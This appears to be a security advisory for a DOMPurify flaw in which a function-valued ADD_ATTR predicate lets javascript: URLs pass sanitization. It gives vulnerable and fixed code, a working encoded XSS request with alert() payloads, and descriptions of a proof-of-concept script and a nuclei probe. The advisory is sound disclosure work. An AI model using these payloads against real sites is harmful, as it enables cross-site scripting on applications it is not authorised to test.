# GHSA-cjmm-f4jc-qw8r — DOMPurify `ADD_ATTR` predicate skips URI validation

**CVE:** CVE-2026-65912 · **CWE-183** (Permissive List of Allowed Inputs) ·
**Product:** DOMPurify (npm package `dompurify`, cure53/DOMPurify) ·
**Affected:** 3.3.0 – 3.4.1 · **Fixed:** 3.4.2

## What the bug is

DOMPurify accepts `ADD_ATTR` either as an array of attribute names or, since
3.3.0, as a predicate function `(attributeName, tagName) => boolean`. The
function form is stored in `EXTRA_ELEMENT_HANDLING.attributeCheck`.

In 3.3.0 – 3.4.1, `_isValidAttribute()` checks that predicate as an early
"this attribute is safe" branch, **before** the value checks:

```js
// src/purify.ts, DOMPurify 3.3.0 – 3.4.1
} else if (ALLOW_ARIA_ATTR && regExpTest(ARIA_ATTR, lcName)) {
  // This attribute is safe
} else if (
  EXTRA_ELEMENT_HANDLING.attributeCheck instanceof Function &&
  EXTRA_ELEMENT_HANDLING.attributeCheck(lcName, lcTag)
) {
  // This attribute is safe          <-- returns true, value never checked
} else if (!ALLOWED_ATTR[lcName] || FORBID_ATTR[lcName]) {
  ...
} else if (URI_SAFE_ATTRIBUTES[lcName]) {
  ...
} else if (regExpTest(IS_ALLOWED_URI, stringReplace(value, ATTR_WHITESPACE, ''))) {
  ...
```

So any attribute/tag pair the application's predicate accepts skips
`IS_ALLOWED_URI` (and the `data:` / unknown-protocol logic). A value such as
`javascript:alert(document.domain)` survives sanitization.

The fix (commit `6bc35973f0c6e7fa2344037af024fe0cf9cfa6e2`, released in 3.4.2)
turns the predicate into a *name* check only and keeps the value checks:

```js
// src/purify.ts, DOMPurify 3.4.2
const nameIsPermitted =
  ALLOWED_ATTR[lcName] ||
  (EXTRA_ELEMENT_HANDLING.attributeCheck instanceof Function &&
    EXTRA_ELEMENT_HANDLING.attributeCheck(lcName, lcTag));

if (ALLOW_DATA_ATTR && regExpTest(DATA_ATTR, lcName)) {
  return true;
}
if (ALLOW_ARIA_ATTR && regExpTest(ARIA_ATTR, lcName)) {
  return true;
}
if (!nameIsPermitted) {
  /* custom-element fallbacks only */
  ...
}
/* value checks still run: URI_SAFE_ATTRIBUTES, IS_ALLOWED_URI, ... */
```

## Preconditions

The application must configure DOMPurify with a function-valued `ADD_ATTR`
predicate and render the sanitized markup into a page. The predicate is
supplied by the application (for example "allow `href` on `<a>`"), not by the
attacker; the attacker supplies the HTML that is sanitized.

## Proof

A server-side "comment preview" harness (Node 22 + jsdom 26.1.0 + the
vulnerable `dompurify` package) sanitizes the `html` query parameter with

```js
const ADD_ATTR = (name, tag) => tag === 'a' && name === 'href';
DOMPurify.sanitize(dirty, { ADD_ATTR });
```

and renders the result inside `<div class="comment">…</div>`.

Request:

```
GET /preview?html=%3Ca%20href%3D%22javascript%3Aalert(1)%22%20onclick%3D%22alert(2)%22%3Eclick%3C%2Fa%3E
```

| build | rendered sanitized markup |
| --- | --- |
| dompurify 3.4.1 | `<div class="comment"><a href="javascript:alert(1)">click</a></div>` |
| dompurify 3.4.2 | `<div class="comment"><a>click</a></div>` |

On 3.4.1 the `javascript:` URL survives in the predicate-accepted `href`
attribute; the `onclick` handler (not accepted by the predicate) is removed,
and a control payload `<img src="javascript:alert(3)" onerror="alert(4)">`
becomes `<img>` on both builds, showing the sanitizer is running and the
bypass is tied to the predicate-accepted attribute.

## Reproducing

`poc.py` is standard-library Python 3.12:

```
python3 -I poc.py <host> <port>
```

It sends the payload above to `/preview` (override with `POC_PATH`), requires
the `class="comment"` container, requires `onclick` to be absent, and prints

```
ONEDAY-PROOF: sanitized output kept javascript: URI in predicate-allowed attribute: <a href="javascript:alert(1)">click</a> (onclick stripped; control <img src=javascript:...> stripped to <img>)
```

with exit code 0 only when the rendered sanitized markup still contains
`href="javascript:alert(1)"`. Exit 1 means the attribute was stripped (fixed
build); exit 2 means a connection error or an unexpected response.

`GHSA-cjmm-f4jc-qw8r.yaml` is the nuclei v3 template for the same probe (status 200 +
`href="javascript:alert(1)"` + `class="comment"` + negative `onclick=`).

## Impact

DOM-based XSS in the origin of any application that sanitizes attacker HTML
with an affected DOMPurify version and an `ADD_ATTR` predicate. The sanitizer
hands back an executable `javascript:` URL; script runs when a victim activates
the crafted link.

## Remediation

Upgrade to DOMPurify 3.4.2 or later. If upgrading is not possible, do not use a
function-valued `ADD_ATTR` for attributes that can carry URLs, or filter the
value of such attributes for unsafe schemes after sanitization.
